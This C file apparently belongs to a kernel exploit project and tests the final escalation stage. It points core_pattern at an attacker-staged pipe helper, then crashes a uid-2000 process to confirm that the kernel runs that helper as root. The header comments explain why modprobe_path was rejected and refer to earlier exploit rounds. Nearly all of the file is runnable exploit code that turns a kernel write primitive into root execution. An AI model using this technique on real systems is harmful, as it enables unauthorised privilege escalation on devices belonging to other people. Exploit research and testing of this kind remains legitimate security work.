/* Escalation vehicle: does a uid-2000 process get code run as root?
 *
 * This is the "last 10 metres" of the exploit, tested independently of the
 * memory-corruption stage.  The exploit's whole payoff is ONE arbitrary 8-byte
 * write to a *global* address; if that write can point core_pattern at a file
 * the attacker already wrote, then root follows without ever needing
 * current->task_struct -- the address that notes/ROUND33..R46 spent 15 rounds
 * failing to obtain.
 *
 * Two candidate vehicles were considered:
 *
 *   modprobe_path  -- REJECTED.  __request_module() decrements
 *                     kmod_concurrent_max first, and on this build it is
 *                     already exhausted at boot, so call_modprobe() is never
 *                     reached (work/logs/mp-probe-r2.log:
 *                     "kmod_concurrent_max (0) close to 0 ... throttling",
 *                     then "cannot be processed ... giving up").  A write to
 *                     modprobe_path would therefore have no observable effect,
 *                     which is exactly the kind of dead end that wastes rounds.
 *
 *   core_pattern   -- TESTED HERE.  do_coredump()'s pipe branch calls
 *                     call_usermodehelper_exec() directly, with no kmod
 *                     counter, so it is not subject to that throttling.
 *
 * The test is deliberately adversarial about privilege:
 *   - the helper binary is written by a process that has already dropped to
 *     uid 2000 (so "can the attacker stage a payload" is part of the test);
 *   - the crash happens in that same uid-2000 process;
 *   - success requires the *kernel-invoked* helper to report uid 0.
 * A probe that runs everything as root would prove nothing, since qemu-init is
 * PID 1 and the harness payload starts as root (notes/ROUND34).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#define SELF_PATH   "/exploit"
#define HELPER_PATH "/data/local/tmp/h"
#define MARKER      "/data/local/tmp/core_marker"

static void note(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int read_file(const char *path, char *buf, size_t len)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    ssize_t n = read(fd, buf, len - 1);
    close(fd);
    if (n < 0)
        return -1;
    buf[n] = 0;
    return (int)n;
}

static int write_file(const char *path, const char *data, size_t len, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0)
        return -1;
    size_t off = 0;
    while (off < len) {
        ssize_t n = write(fd, data + off, len - off);
        if (n <= 0) {
            close(fd);
            return -1;
        }
        off += (size_t)n;
    }
    close(fd);
    chmod(path, mode);
    return 0;
}

static int copy_self_to(const char *dst)
{
    int in = open(SELF_PATH, O_RDONLY);
    if (in < 0)
        return -1;
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (out < 0) {
        close(in);
        return -1;
    }
    char buf[65536];
    for (;;) {
        ssize_t n = read(in, buf, sizeof(buf));
        if (n < 0) {
            close(in);
            close(out);
            return -1;
        }
        if (n == 0)
            break;
        ssize_t off = 0;
        while (off < n) {
            ssize_t w = write(out, buf + off, (size_t)(n - off));
            if (w <= 0) {
                close(in);
                close(out);
                return -1;
            }
            off += w;
        }
    }
    close(in);
    close(out);
    chmod(dst, 0755);
    return 0;
}

/* Runs only when the kernel execs us as the core-dump pipe handler.  The core
 * itself is on stdin; we only need our own credentials. */
static int helper_main(void)
{
    char status[1024] = {0};
    int fd = open("/proc/self/status", O_RDONLY);
    if (fd >= 0) {
        ssize_t n = read(fd, status, sizeof(status) - 1);
        if (n < 0)
            status[0] = 0;
        close(fd);
    }
    const char *caps = strstr(status, "CapEff:");
    const char *nuid = strstr(status, "Uid:");

    const char *crash_alt = "/data/local/tmp/marker";
    int m = open(crash_alt, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (m < 0)
        m = open(MARKER, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (m >= 0) {
        char line[512];
        int n = snprintf(line, sizeof(line),
                         "helper_uid=%d helper_euid=%d\nMARK_CORE_RAN\n",
                         getuid(), geteuid());
        ssize_t ignored = write(m, line, (size_t)n);
        (void)ignored;
        if (caps) {
            const char *e = strchr(caps, '\n');
            if (e) {
                ignored = write(m, caps, (size_t)(e - caps));
                (void)ignored;
                ignored = write(m, "\n", 1);
                (void)ignored;
            }
        }
        if (nuid) {
            const char *e = strchr(nuid, '\n');
            if (e) {
                ignored = write(m, nuid, (size_t)(e - nuid));
                (void)ignored;
                ignored = write(m, "\n", 1);
                (void)ignored;
            }
        }
        close(m);
    }
    return 0;
}

/* Body of the uid-2000 victim: stage the helper, then die from a real fault. */
static void victim_body(void)
{
    seteuid(0);
    setegid(0);
    setuid(2000);
    setgid(2000);
    printf("[cp] victim uid=%d euid=%d\n", getuid(), geteuid());
    fflush(stdout);

    /* Can an unprivileged process still read our binary and stage a copy? */
    int rc = copy_self_to(HELPER_PATH);
    printf("[cp] victim staged helper: %s\n", rc == 0 ? "ok" : strerror(errno));
    fflush(stdout);

    /* setuid() clears dumpable, which makes /proc/<pid>/... checks fail and
     * suppresses the core dump entirely -- the same trap documented in
     * notes/ROUND38.  Restore it before crashing. */
    prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);

    struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
    setrlimit(RLIMIT_CORE, &rl);

    /* Real SIGSEGV so do_coredump() runs its normal path. */
    volatile int *bad = (volatile int *)0x12345000;
    *bad = 1;
    _exit(0);
}

int main(int argc, char **argv)
{
    if (argc > 1 && strcmp(argv[1], "helper") == 0)
        return helper_main();

    char buf[1024];
    note("[cp] uid=%d euid=%d\n", getuid(), geteuid());

    if (read_file("/proc/sys/kernel/core_pattern", buf, sizeof(buf)) < 0) {
        note("[cp] cannot read core_pattern: %s\n", strerror(errno));
        return 1;
    }
    note("[cp] core_pattern before = '%s'\n", buf);

    /* clear any stale marker so a leftover from a previous run cannot pass */
    unlink("/data/local/tmp/core_marker");
    unlink("/data/local/tmp/marker");
    unlink(HELPER_PATH);

    /* The setup steps below are root-only (they stand in for the arbitrary
     * write the exploit has yet to earn).  Everything after them runs as
     * uid 2000. */
    int fd = open("/proc/sys/kernel/core_pattern", O_WRONLY);
    if (fd < 0) {
        note("[cp] core_pattern not writable: %s\n", strerror(errno));
        return 1;
    }
    const char *pattern = "|" HELPER_PATH " helper";
    if (write(fd, pattern, strlen(pattern)) < 0)
        note("[cp] write core_pattern: %s\n", strerror(errno));
    close(fd);
    if (read_file("/proc/sys/kernel/core_pattern", buf, sizeof(buf)) > 0)
        note("[cp] core_pattern after  = '%s'\n", buf);

    int lim = open("/proc/sys/kernel/core_pipe_limit", O_WRONLY);
    if (lim >= 0) {
        ssize_t ignored = write(lim, "16", 2);
        (void)ignored;
        close(lim);
    }

    note("[cp] forking uid-2000 victim that stages the helper and crashes\n");
    fflush(stdout);

    pid_t p = fork();
    if (p == 0) {
        victim_body();
        _exit(1);
    }
    int st = 0;
    waitpid(p, &st, 0);
    note("[cp] victim status=%d signal=%d\n", st,
         WIFSIGNALED(st) ? WTERMSIG(st) : -1);

    /* call_usermodehelper runs on a workqueue; the core writer also has to
     * drain.  Give it a moment. */
    sleep(3);

    int n = read_file("/data/local/tmp/marker", buf, sizeof(buf));
    const char *marker_path = "/data/local/tmp/marker";
    if (n <= 0) {
        n = read_file(MARKER, buf, sizeof(buf));
        marker_path = MARKER;
    }
    if (n <= 0) {
        note("[cp] RESULT: pipe handler did NOT run (no marker)\n");
        return 1;
    }
    note("[cp] marker (%s):\n%s", marker_path, buf);
    if (strstr(buf, "MARK_CORE_RAN") && strstr(buf, "helper_uid=0")) {
        note("[cp] RESULT: KERNEL-EXEC-AS-ROOT confirmed "
             "(uid-2000 crash -> uid-0 helper)\n");
        return 0;
    }
    note("[cp] RESULT: helper ran but NOT as uid 0\n");
    return 1;
}